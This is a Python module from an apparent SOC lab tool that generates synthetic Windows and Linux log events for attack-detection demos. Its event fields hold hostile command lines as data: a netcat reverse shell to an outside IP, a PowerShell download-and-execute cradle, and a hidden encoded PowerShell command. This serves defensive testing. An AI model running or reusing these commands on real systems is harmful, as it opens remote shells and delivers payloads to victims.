"""Built-in controlled synthetic event generator for SOC lab testing and attack reconstruction demos.

All generated events are strictly tagged `is_synthetic=True` so analysts and dashboards
clearly distinguish simulated lab activity from real endpoint telemetry.
"""

from __future__ import annotations

import uuid
from datetime import timedelta

from attacktrace.models import utcnow
from attacktrace.pipeline import ingest_records


SCENARIOS = {
    "brute_force_and_compromise": {
        "label": "Windows Brute Force -> Successful Login -> Privilege Escalation -> Suspicious PowerShell",
        "description": "Simulates 6 failed RDP/Windows logins (4625) from 185.220.101.42, followed by a successful login (4624), new account creation (4720), Administrators group addition (4732), and encoded PowerShell execution.",
    },
    "linux_ssh_intrusion": {
        "label": "Linux SSH Brute Force -> Root Login -> Sudo Escalation -> Reverse Shell Attempt",
        "description": "Simulates 6 failed SSH attempts from 45.155.205.91, successful SSH login, useradd persistence, sudo group addition, and suspicious outbound nc connection.",
    },
    "powershell_c2_beaconing": {
        "label": "Suspicious PowerShell Download Cradle & Outbound C2 Connection",
        "description": "Simulates an encoded PowerShell download cradle followed by a Sysmon Event ID 3 outbound connection to port 4444 and a new Windows service creation (7045).",
    },
    "failed_login_burst": {
        "label": "Repeated Failed Logins Only (No Compromise)",
        "description": "Simulates 6 failed authentication attempts without a subsequent successful login to test AT-001/AT-011 thresholds.",
    },
}


def generate_scenario(scenario_name: str) -> dict:
    if scenario_name not in SCENARIOS:
        raise ValueError(f"Unknown scenario '{scenario_name}'. Valid: {', '.join(SCENARIOS.keys())}")

    now = utcnow()
    run_id = uuid.uuid4().hex[:6]
    records = []

    if scenario_name == "brute_force_and_compromise":
        host = "WIN-SRV-LAB01"
        user = "j.doe"
        attacker_ip = "185.220.101.42"
        for i in range(6):
            ts = (now - timedelta(seconds=120 - i * 10)).isoformat()
            records.append({
                "event_uid": f"syn-{run_id}-bf-{i}",
                "event_timestamp": ts,
                "hostname": host,
                "os_type": "windows",
                "username": user,
                "source_ip": attacker_ip,
                "source_event_id": "4625",
                "event_category": "auth_failure",
                "severity": "medium",
                "collector_source": "synthetic_generator",
                "LogonType": "10",
                "raw_event": f"[SYNTHETIC] WinEvent 4625: An account failed to log on. Account: {user}, Source IP: {attacker_ip}",
            })
        records.append({
            "event_uid": f"syn-{run_id}-ok",
            "event_timestamp": (now - timedelta(seconds=50)).isoformat(),
            "hostname": host,
            "os_type": "windows",
            "username": user,
            "source_ip": attacker_ip,
            "source_event_id": "4624",
            "event_category": "remote_login",
            "severity": "medium",
            "collector_source": "synthetic_generator",
            "LogonType": "10",
            "raw_event": f"[SYNTHETIC] WinEvent 4624: An account was successfully logged on (LogonType 10). Account: {user}, Source IP: {attacker_ip}",
        })
        records.append({
            "event_uid": f"syn-{run_id}-uadd",
            "event_timestamp": (now - timedelta(seconds=35)).isoformat(),
            "hostname": host,
            "os_type": "windows",
            "username": "svc_backup_tmp",
            "source_ip": attacker_ip,
            "source_event_id": "4720",
            "event_category": "account_creation",
            "severity": "medium",
            "collector_source": "synthetic_generator",
            "raw_event": "[SYNTHETIC] WinEvent 4720: A user account was created. TargetAccount: svc_backup_tmp by j.doe",
        })
        records.append({
            "event_uid": f"syn-{run_id}-grp",
            "event_timestamp": (now - timedelta(seconds=25)).isoformat(),
            "hostname": host,
            "os_type": "windows",
            "username": "svc_backup_tmp",
            "source_ip": attacker_ip,
            "source_event_id": "4732",
            "event_category": "privilege_group_change",
            "severity": "high",
            "collector_source": "synthetic_generator",
            "TargetGroup": "Administrators",
            "raw_event": "[SYNTHETIC] WinEvent 4732: Member svc_backup_tmp added to security-enabled local group Administrators",
        })
        records.append({
            "event_uid": f"syn-{run_id}-ps",
            "event_timestamp": (now - timedelta(seconds=10)).isoformat(),
            "hostname": host,
            "os_type": "windows",
            "username": user,
            "source_ip": attacker_ip,
            "source_event_id": "1",
            "event_category": "process_execution",
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            "severity": "high",
            "collector_source": "synthetic_generator",
            "raw_event": "[SYNTHETIC] Sysmon Event 1: Process Create powershell.exe -nop -w hidden -EncodedCommand ...",
        })

    elif scenario_name == "linux_ssh_intrusion":
        host = "lin-web-lab02"
        attacker_ip = "45.155.205.91"
        for i in range(5):
            ts_str = (now - timedelta(seconds=90 - i * 8)).strftime("%b %d %H:%M:%S")
            records.append({
                "event_uid": f"syn-{run_id}-sshf-{i}",
                "raw_line": f"{ts_str} {host} sshd[410{i}]: Failed password for admin from {attacker_ip} port 5231{i} ssh2",
                "collector_source": "synthetic_generator",
                "is_synthetic": True,
            })
        records.append({
            "event_uid": f"syn-{run_id}-sshok",
            "raw_line": f"{(now - timedelta(seconds=40)).strftime('%b %d %H:%M:%S')} {host} sshd[4199]: Accepted password for admin from {attacker_ip} port 52399 ssh2",
            "collector_source": "synthetic_generator",
            "is_synthetic": True,
        })
        records.append({
            "event_uid": f"syn-{run_id}-uadd",
            "raw_line": f"{(now - timedelta(seconds=30)).strftime('%b %d %H:%M:%S')} {host} useradd[4210]: new user: name=audit_tmp, UID=1099, GID=1099, home=/home/audit_tmp",
            "collector_source": "synthetic_generator",
            "is_synthetic": True,
        })
        records.append({
            "event_uid": f"syn-{run_id}-sudo",
            "raw_line": f"{(now - timedelta(seconds=20)).strftime('%b %d %H:%M:%S')} {host} usermod[4215]: add 'audit_tmp' to group 'sudo'",
            "collector_source": "synthetic_generator",
            "is_synthetic": True,
        })
        records.append({
            "event_uid": f"syn-{run_id}-nc",
            "event_timestamp": (now - timedelta(seconds=10)).isoformat(),
            "hostname": host,
            "os_type": "linux",
            "username": "admin",
            "source_ip": attacker_ip,
            "destination_ip": "45.155.205.91",
            "event_category": "network_connection",
            "process_name": "nc",
            "command_line": "nc -e /bin/sh 45.155.205.91 4444",
            "DestinationPort": "4444",
            "severity": "high",
            "collector_source": "synthetic_generator",
            "raw_event": "[SYNTHETIC] Outbound socket connection: nc -e /bin/sh 45.155.205.91 4444",
        })

    elif scenario_name == "powershell_c2_beaconing":
        host = "WIN-WS-FIN04"
        user = "m.patel"
        records = [
            {
                "event_uid": f"syn-{run_id}-ps1",
                "event_timestamp": (now - timedelta(seconds=45)).isoformat(),
                "hostname": host,
                "os_type": "windows",
                "username": user,
                "source_event_id": "1",
                "event_category": "process_execution",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage2.ps1')",
                "severity": "high",
                "collector_source": "synthetic_generator",
                "raw_event": "[SYNTHETIC] Sysmon 1: powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage2.ps1')",
            },
            {
                "event_uid": f"syn-{run_id}-net",
                "event_timestamp": (now - timedelta(seconds=30)).isoformat(),
                "hostname": host,
                "os_type": "windows",
                "username": user,
                "destination_ip": "198.51.100.77",
                "DestinationPort": "4444",
                "source_event_id": "3",
                "event_category": "network_connection",
                "process_name": "powershell.exe",
                "severity": "medium",
                "collector_source": "synthetic_generator",
                "raw_event": "[SYNTHETIC] Sysmon 3: Network connection detected powershell.exe -> 198.51.100.77:4444",
            },
            {
                "event_uid": f"syn-{run_id}-svc",
                "event_timestamp": (now - timedelta(seconds=15)).isoformat(),
                "hostname": host,
                "os_type": "windows",
                "username": user,
                "source_event_id": "7045",
                "event_category": "service_creation",
                "process_name": "services.exe",
                "command_line": "C:\\Users\\Public\\updater_svc.exe",
                "severity": "high",
                "collector_source": "synthetic_generator",
                "raw_event": "[SYNTHETIC] WinEvent 7045: A service was installed in the system: SysHealthUpdater (C:\\Users\\Public\\updater_svc.exe)",
            },
        ]

    elif scenario_name == "failed_login_burst":
        host = "WIN-DC-LAB01"
        attacker_ip = "203.0.113.88"
        for i in range(6):
            records.append({
                "event_uid": f"syn-{run_id}-fl-{i}",
                "event_timestamp": (now - timedelta(seconds=60 - i * 8)).isoformat(),
                "hostname": host,
                "os_type": "windows",
                "username": "administrator",
                "source_ip": attacker_ip,
                "source_event_id": "4625",
                "event_category": "auth_failure",
                "severity": "medium",
                "collector_source": "synthetic_generator",
                "raw_event": f"[SYNTHETIC] WinEvent 4625: Failed logon for administrator from {attacker_ip}",
            })

    result = ingest_records(
        records,
        default_source="synthetic_generator",
        is_synthetic=True,
    )
    result["scenario"] = scenario_name
    return result
